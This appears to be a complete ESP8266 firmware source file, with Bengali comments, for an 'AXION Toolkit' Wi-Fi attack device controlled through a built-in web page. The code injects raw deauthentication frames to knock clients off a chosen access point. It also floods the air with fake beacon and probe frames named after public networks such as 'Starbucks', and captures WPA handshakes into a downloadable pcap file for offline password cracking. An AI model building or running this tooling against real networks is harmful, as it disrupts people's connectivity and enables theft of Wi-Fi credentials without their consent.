#include <ESP8266WiFi.h>
#include <ESPAsyncWebServer.h>

extern "C" {
  #include "user_interface.h"
}

// ============ কনফিগ ============
const char* AP_SSID = "AxionToolkit";
const char* AP_PASS = "axion1234";
const int   AP_CHANNEL = 1;

AsyncWebServer server(80);

// ============ স্টেট ============
bool deauthActive  = false;
bool beaconActive  = false;
bool probeActive   = false;
bool captureActive = false;
bool haveTarget    = false;
bool snifferRunning= false;

uint8_t targetBssid[6];
uint8_t targetChannel = AP_CHANNEL;

uint32_t pktCount   = 0;
uint32_t eapolCount = 0;
bool eapolSeen[4]   = {false,false,false,false};

unsigned long lastDeauth = 0;
unsigned long lastBeacon = 0;
unsigned long lastProbe  = 0;

// ============ PCAP বাফার ============
#define PCAP_MAX 16384
uint8_t* pcapBuf = nullptr;
size_t   pcapLen = 0;

// ============ POST body বাফার ============
char   postBuf[512];
size_t postPos = 0;

// ============ ফরওয়ার্ড ডিক্লেয়ারেশন ============
void snifferCb(uint8_t* buf, uint16_t len);
void enableSniffer();
void disableSniffer();
bool isEapol(const uint8_t* buf, uint16_t len, int* msgNum);
void writePcapHeader();
void writePcapPacket(const uint8_t* data, uint16_t len);
void sendDeauth(uint8_t* bssid);
void sendBeacon(const char* ssid);
void sendProbe(const char* ssid);
String jsonEscape(const String& s);
bool collectPostBody(uint8_t* data, size_t len, size_t index, size_t total);
void setupWeb();

// ============ Embedded Web UI ============
const char INDEX_HTML[] = R"rawliteral(
<!doctype html>
<html><head><meta charset="utf-8"><title>AXION Toolkit</title>
<style>
 body{font-family:monospace;background:#0b0f14;color:#e6edf3;margin:20px}
 h1{color:#58a6ff}
 button{background:#21262d;color:#e6edf3;border:1px solid #30363d;padding:8px 14px;
        margin:3px;border-radius:6px;cursor:pointer;font-family:inherit}
 button:hover{background:#30363d}
 button:disabled{opacity:0.5;cursor:not-allowed}
 .ok{color:#3fb950}.warn{color:#d29922}.err{color:#f85149}
 table{width:100%;border-collapse:collapse;margin-top:10px}
 th,td{border:1px solid #30363d;padding:6px;font-size:13px;text-align:left}
 th{background:#161b22}
 #status{margin:14px 0;padding:10px;background:#010409;border:1px solid #30363d;
         border-radius:6px;font-size:13px;white-space:pre-wrap}
</style></head><body>
<h1>AXION &middot; ESP8266 Toolkit</h1>
<div>
 <button id="btnScan" onclick="scan()">Scan APs</button>
 <button onclick="toggle('beacon',true)">Beacon ON</button>
 <button onclick="toggle('beacon',false)">Beacon OFF</button>
 <button onclick="toggle('probe',true)">Probe ON</button>
 <button onclick="toggle('probe',false)">Probe OFF</button>
 <button onclick="stopCapture()">Stop Capture</button>
 <button onclick="downloadPcap()">Download .pcap</button>
 <button onclick="clearPcap()">Clear File</button>
</div>
<table id="aps"><thead><tr>
 <th>SSID</th><th>BSSID</th><th>Ch</th><th>RSSI</th><th>Actions</th>
</tr></thead><tbody></tbody></table>
<div id="status">ready</div>
<script>
async function scan(){
  const btn = document.getElementById('btnScan');
  btn.disabled = true;
  log('Starting background scan (takes ~5s)...');
  
  try {
    // ১. স্ক্যান শুরু করুন
    await fetch('/api/scan_start');
    
    let attempts = 0;
    const interval = setInterval(async () => {
      attempts++;
      if(attempts > 20) { 
        clearInterval(interval);
        btn.disabled = false;
        log('Scan timeout.', 'err');
        return;
      }
      
      try {
        // ২. স্ট্যাটাস চেক করুন
        const res = await fetch('/api/scan_status');
        const text = await res.text();
        
        if(text === 'scanning') {
          log('Scanning in progress...');
          return;
        }
        
        clearInterval(interval);
        btn.disabled = false;
        
        if(text === 'failed') {
          log('Scan failed.', 'err');
          return;
        }
        
        // ৩. ডাটা পার্স করুন
        const j = JSON.parse(text);
        const tb=document.querySelector('#aps tbody'); 
        tb.innerHTML='';
        
        if(j.aps.length === 0) {
          log('No APs found. Check 2.4GHz is enabled.', 'warn');
        } else {
          j.aps.forEach(a=>{
            const tr=document.createElement('tr');
            tr.innerHTML=`<td>${a.ssid||'(hidden)'}</td><td>${a.bssid}</td>
              <td>${a.ch}</td><td>${a.rssi}</td>
              <td>
                <button onclick="startCapture('${a.bssid}',${a.ch})">Capture</button>
                <button onclick="startDeauth('${a.bssid}',${a.ch})">Deauth</button>
              </td>`;
            tb.appendChild(tr);
          });
          log(`Found ${j.aps.length} APs`, 'ok');
        }
      } catch(e) {
        // কানেকশন সাময়িক কাটলে রিট্রাই করবে
        log('Poll error (retrying): ' + e.message, 'warn');
      }
    }, 1000); // প্রতি ১ সেকেন্ড পর চেক করবে
    
  } catch(e) {
    btn.disabled = false;
    log('Start error: ' + e.message, 'err');
  }
}

async function toggle(type,on){
  await fetch('/api/toggle',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({type,on})});
  log(`${type} ${on?'ON':'OFF'}`);
}

async function startDeauth(bssid,ch){
  await fetch('/api/capture',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({start:true,bssid,ch})});
  await toggle('deauth',true);
  log(`deauth -> ${bssid}`);
}

async function startCapture(bssid,ch){
  await fetch('/api/capture',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({start:true,bssid,ch})});
  log(`capture started on ${bssid} (ch ${ch})`);
  poll();
}

async function stopCapture(){
  await fetch('/api/capture',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({start:false})});
  log('capture stopped');
}

async function downloadPcap(){ 
  window.location='/api/download'; 
}

async function clearPcap(){ 
  await fetch('/api/clear',{method:'POST'}); 
  log('cleared'); 
}

let pollTimer=null;
function poll(){
  if(pollTimer) clearInterval(pollTimer);
  pollTimer=setInterval(async ()=>{
    try{
      const r=await fetch('/api/status'); 
      const s=await r.json();
      document.getElementById('status').innerHTML=
        `capture:${s.capture}  deauth:${s.deauth}  beacon:${s.beacon}  probe:${s.probe}\n`+
        `sniffer:${s.sniffer}  packets:${s.packets}  EAPOL:${s.eapol}  bytes:${s.bytes}\n`+
        `M1:${s.m1?'Y':'N'} M2:${s.m2?'Y':'N'} M3:${s.m3?'Y':'N'} M4:${s.m4?'Y':'N'}\n`+
        `4-way: ${s.complete?'<span class="ok">COMPLETE</span>':'<span class="warn">waiting...</span>'}`;
    }catch(e){}
  },1500);
}

function log(m, cls){
  const el=document.getElementById('status');
  const span = document.createElement('div');
  if(cls) span.className = cls;
  span.innerHTML=`[${new Date().toLocaleTimeString()}] ${m}`;
  el.insertBefore(span, el.firstChild);
}
</script></body></html>
)rawliteral";

// ============ Sniffer on/off ============
void enableSniffer(){
  if(snifferRunning) return;
  wifi_set_promiscuous_rx_cb(snifferCb);
  wifi_promiscuous_enable(1);
  snifferRunning = true;
}

void disableSniffer(){
  if(!snifferRunning) return;
  wifi_promiscuous_enable(0);
  wifi_set_promiscuous_rx_cb(nullptr);
  snifferRunning = false;
}

// ============ PCAP ============
void writePcapHeader() {
  if(!pcapBuf) return;
  struct __attribute__((packed)) {
    uint32_t magic, sigfigs, snaplen, network;
    uint16_t major, minor;
    int32_t  thiszone;
  } hdr = {0xa1b2c3d4, 0, 65535, 105, 2, 4, 0};
  memcpy(pcapBuf, &hdr, sizeof(hdr));
  pcapLen = sizeof(hdr);
}

void writePcapPacket(const uint8_t* data, uint16_t len) {
  if(!pcapBuf) return;
  if(pcapLen + 16 + len > PCAP_MAX) return;
  struct __attribute__((packed)) {
    uint32_t ts_sec, ts_usec, incl_len, orig_len;
  } rec;
  uint32_t now = millis();
  rec.ts_sec  = now / 1000;
  rec.ts_usec = (now % 1000) * 1000;
  rec.incl_len = rec.orig_len = len;
  memcpy(pcapBuf + pcapLen, &rec, sizeof(rec));
  pcapLen += sizeof(rec);
  memcpy(pcapBuf + pcapLen, data, len);
  pcapLen += len;
  pktCount++;
}

// ============ EAPOL ============
bool isEapol(const uint8_t* buf, uint16_t len, int* msgNum) {
  uint16_t hdrLen = 24;
  uint16_t fc = buf[0] | (buf[1] << 8);
  uint8_t type    = (fc >> 2) & 0x3;
  uint8_t subtype = (fc >> 4) & 0xF;
  if(type != 2) return false;
  if(subtype & 0x8) hdrLen += 2;
  if(len < hdrLen + 12) return false;
  const uint8_t* llc = buf + hdrLen;
  if(!(llc[0]==0xAA && llc[1]==0xAA && llc[2]==0x03)) return false;
  if(!(llc[6]==0x88 && llc[7]==0x8E)) return false;
  const uint8_t* eapol = llc + 8;
  if(eapol[1] != 0x03) return false;
  const uint8_t* key = eapol + 4;
  uint16_t ki = (key[1] << 8) | key[2];
  bool ack=ki&0x0080, mic=ki&0x0100, secure=ki&0x0200, install=ki&0x0040;
  if( ack && !mic)                              *msgNum = 1;
  else if( ack &&  mic && !secure && !install)  *msgNum = 2;
  else if( ack &&  mic &&  secure)              *msgNum = 3;
  else if(!ack &&  mic)                         *msgNum = 4;
  else return false;
  return true;
}

// ============ Sniffer callback ============
void snifferCb(uint8_t* buf, uint16_t len) {
  if(len < 24) return;
  if(!captureActive || !haveTarget) return;
  bool match = false;
  for(int i=0;i<6;i++){
    if((buf[10+i]==targetBssid[i]) || (buf[16+i]==targetBssid[i])) { match=true; break; }
  }
  if(!match) return;
  int msg = 0;
  if(isEapol(buf, len, &msg)) { eapolSeen[msg-1] = true; eapolCount++; }
  writePcapPacket(buf, len);
}

// ============ Attacks ============
void sendDeauth(uint8_t* bssid) {
  uint8_t pkt[26] = {
    0xC0,0x00,0x00,0x00,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0,0,0,0,0,0, 0,0,0,0,0,0,
    0x00,0x00, 0x07,0x00
  };
  memcpy(&pkt[10], bssid, 6);
  memcpy(&pkt[16], bssid, 6);
  wifi_send_pkt_freedom(pkt, 26, 0);
}

const char* spamSSIDs[] = {"FreeWiFi","Starbucks","Guest","Home","Airport","Public"};

void sendBeacon(const char* ssid) {
  uint8_t pkt[128]; memset(pkt, 0, sizeof(pkt));
  uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  pkt[0] = 0x80;
  memcpy(&pkt[4],  bc, 6);
  for(int i=0;i<6;i++) pkt[10+i] = random(256);
  memcpy(&pkt[16], bc, 6);
  int s = strlen(ssid); if(s > 32) s = 32;
  pkt[36] = 0x00; pkt[37] = s;
  memcpy(&pkt[38], ssid, s);
  wifi_send_pkt_freedom(pkt, 38 + s, 0);
}

void sendProbe(const char* ssid) {
  uint8_t pkt[128]; memset(pkt, 0, sizeof(pkt));
  uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  pkt[0] = 0x40;
  memcpy(&pkt[4],  bc, 6);
  for(int i=0;i<6;i++) pkt[10+i] = random(256);
  memcpy(&pkt[16], bc, 6);
  int s = strlen(ssid); if(s > 32) s = 32;
  pkt[24] = 0x00; pkt[25] = s;
  memcpy(&pkt[26], ssid, s);
  wifi_send_pkt_freedom(pkt, 26 + s, 0);
}

// ============ JSON helper ============
String jsonEscape(const String& s){
  String o; o.reserve(s.length() + 4);
  for(size_t i=0;i<s.length();i++){
    char c = s[i];
    if(c=='"')       o += "\\\"";
    else if(c=='\\') o += "\\\\";
    else if(c=='\n') o += "\\n";
    else if(c=='\r') o += "\\r";
    else if(c=='\t') o += "\\t";
    else if((uint8_t)c < 0x20) o += ' ';
    else o += c;
  }
  return o;
}

// ============ POST body সংগ্রহ ============
bool collectPostBody(uint8_t* data, size_t len, size_t index, size_t total) {
  if(index == 0) postPos = 0;
  if(postPos + len >= sizeof(postBuf)) {
    size_t room = sizeof(postBuf) - postPos - 1;
    if(room > 0) { memcpy(postBuf + postPos, data, room); postPos += room; }
  } else {
    memcpy(postBuf + postPos, data, len);
    postPos += len;
  }
  if(index + len < total) return false;
  postBuf[postPos] = 0;
  return true;
}

// ============ Web routes ============
void setupWeb(){
  server.on("/", HTTP_GET, [](AsyncWebServerRequest* r){
    r->send(200, "text/html", INDEX_HTML);
  });

  // ১. স্ক্যান শুরু করার এন্ডপয়েন্ট
  server.on("/api/scan_start", HTTP_GET, [](AsyncWebServerRequest* r){
    disableSniffer();
    WiFi.scanDelete(); // আগের ডাটা মুছুন
    WiFi.scanNetworks(true, true); // Async Scan শুরু
    r->send(200, "text/plain", "started");
  });

  // ২. স্ক্যান স্ট্যাটাস চেক করার এন্ডপয়েন্ট
  server.on("/api/scan_status", HTTP_GET, [](AsyncWebServerRequest* r){
    int8_t n = WiFi.scanComplete();
    
    if(n == WIFI_SCAN_RUNNING) {
      r->send(200, "text/plain", "scanning");
    } 
    else if(n == WIFI_SCAN_FAILED) {
      enableSniffer();
      r->send(200, "text/plain", "failed");
    } 
    else {
      // স্ক্যান শেষ, JSON তৈরি করুন
      String json = "{\"aps\":[";
      for(int i=0;i<n;i++){
        if(i) json += ",";
        json += "{\"ssid\":\""; json += jsonEscape(WiFi.SSID(i));
        json += "\",\"bssid\":\""; json += WiFi.BSSIDstr(i);
        json += "\",\"ch\":"; json += String(WiFi.channel(i));
        json += ",\"rssi\":"; json += String(WiFi.RSSI(i));
        json += "}";
      }
      json += "]}";
      
      WiFi.scanDelete(); // মেমরি ক্লিয়ার
      enableSniffer();   // Sniffer আবার চালু
      
      r->send(200, "application/json", json);
    }
  });

  server.on("/api/capture", HTTP_POST,
    [](AsyncWebServerRequest* r){}, NULL,
    [](AsyncWebServerRequest* r, uint8_t* data, size_t len, size_t index, size_t total){
      if(!collectPostBody(data, len, index, total)) return;
      String body(postBuf);
      bool start = body.indexOf("\"start\":true") >= 0;

      if(start){
        int p = body.indexOf("\"bssid\":\"");
        unsigned int b[6] = {0,0,0,0,0,0};
        if(p >= 0){
          p += 9;
          sscanf(body.c_str() + p, "%x:%x:%x:%x:%x:%x",
                 &b[0],&b[1],&b[2],&b[3],&b[4],&b[5]);
        }
        for(int i=0;i<6;i++) targetBssid[i] = (uint8_t)b[i];

        int cp = body.indexOf("\"ch\":");
        int ch = (cp >= 0) ? atoi(body.c_str() + cp + 5) : AP_CHANNEL;
        if(ch < 1 || ch > 14) ch = AP_CHANNEL;
        targetChannel = (uint8_t)ch;

        if(!pcapBuf) pcapBuf = (uint8_t*)malloc(PCAP_MAX);
        if(!pcapBuf){
          r->send(500, "application/json", "{\"error\":\"malloc failed\"}");
          return;
        }
        writePcapHeader();
        pktCount = 0; eapolCount = 0;
        memset(eapolSeen, 0, sizeof(eapolSeen));

        disableSniffer();
        wifi_set_channel(ch);
        delay(80);
        haveTarget    = true;
        captureActive = true;
        enableSniffer();
      } else {
        captureActive = false;
        disableSniffer();
        wifi_set_channel(AP_CHANNEL);
        delay(50);
        enableSniffer();
      }
      r->send(200, "application/json", "{\"ok\":true}");
    });

  server.on("/api/toggle", HTTP_POST,
    [](AsyncWebServerRequest* r){}, NULL,
    [](AsyncWebServerRequest* r, uint8_t* data, size_t len, size_t index, size_t total){
      if(!collectPostBody(data, len, index, total)) return;
      String body(postBuf);
      bool on = body.indexOf("\"on\":true") >= 0;
      if(body.indexOf("\"type\":\"deauth\"") >= 0) deauthActive = on;
      else if(body.indexOf("\"type\":\"beacon\"") >= 0) beaconActive = on;
      else if(body.indexOf("\"type\":\"probe\"") >= 0) probeActive = on;
      r->send(200, "application/json", "{\"ok\":true}");
    });

  server.on("/api/status", HTTP_GET, [](AsyncWebServerRequest* r){
    String j = "{";
    j += "\"deauth\":";  j += deauthActive   ? "true" : "false";
    j += ",\"beacon\":"; j += beaconActive   ? "true" : "false";
    j += ",\"probe\":";  j += probeActive    ? "true" : "false";
    j += ",\"capture\":";j += captureActive  ? "true" : "false";
    j += ",\"sniffer\":";j += snifferRunning ? "true" : "false";
    j += ",\"packets\":";j += String(pktCount);
    j += ",\"eapol\":";  j += String(eapolCount);
    j += ",\"m1\":";     j += eapolSeen[0] ? "true" : "false";
    j += ",\"m2\":";     j += eapolSeen[1] ? "true" : "false";
    j += ",\"m3\":";     j += eapolSeen[2] ? "true" : "false";
    j += ",\"m4\":";     j += eapolSeen[3] ? "true" : "false";
    j += ",\"complete\":"; j += (eapolSeen[1] && eapolSeen[2]) ? "true" : "false";
    j += ",\"bytes\":";  j += String((unsigned)pcapLen);
    j += "}";
    r->send(200, "application/json", j);
  });

  server.on("/api/download", HTTP_GET, [](AsyncWebServerRequest* r){
    if(!pcapBuf || pcapLen == 0){
      r->send(404, "text/plain", "no capture");
      return;
    }
    AsyncWebServerResponse* resp = r->beginResponse(
      "application/vnd.tcpdump.pcap", pcapLen,
      [](uint8_t* buffer, unsigned int maxLen, unsigned int index) -> unsigned int {
        if(index >= pcapLen) return 0;
        size_t remaining = pcapLen - index;
        size_t toSend = (remaining < maxLen) ? remaining : maxLen;
        memcpy(buffer, pcapBuf + index, toSend);
        return (unsigned int)toSend;
      });
    resp->addHeader("Content-Disposition", "attachment; filename=\"capture.pcap\"");
    r->send(resp);
  });

  server.on("/api/clear", HTTP_POST, [](AsyncWebServerRequest* r){
    pcapLen = 0; pktCount = 0; eapolCount = 0;
    memset(eapolSeen, 0, sizeof(eapolSeen));
    r->send(200, "application/json", "{\"ok\":true}");
  });

  server.begin();
}

// ============ setup / loop ============
void setup(){
  Serial.begin(115200);
  delay(400);
  Serial.println("\n\n=== AXION TOOLKIT BOOT ===");

  WiFi.persistent(false);
  WiFi.mode(WIFI_AP_STA);

  bool ok = WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL, 0, 4);
  Serial.printf("[AP] ok=%d  ssid=%s  ip=%s  mac=%s  ch=%d\n",
                ok, WiFi.softAPSSID().c_str(),
                WiFi.softAPIP().toString().c_str(),
                WiFi.softAPmacAddress().c_str(), AP_CHANNEL);
  
  delay(600);
  setupWeb();
  
  delay(400);
  enableSniffer();
  Serial.printf("[HEAP] free=%u\n", ESP.getFreeHeap());
}

void loop(){
  unsigned long now = millis();

  if(deauthActive && haveTarget && now - lastDeauth > 2000){
    sendDeauth(targetBssid); lastDeauth = now;
  }
  if(beaconActive && now - lastBeacon > 500){
    sendBeacon(spamSSIDs[random(6)]); lastBeacon = now;
  }
  if(probeActive && now - lastProbe > 200){
    sendProbe(spamSSIDs[random(6)]); lastProbe = now;
  }
  delay(10);
}
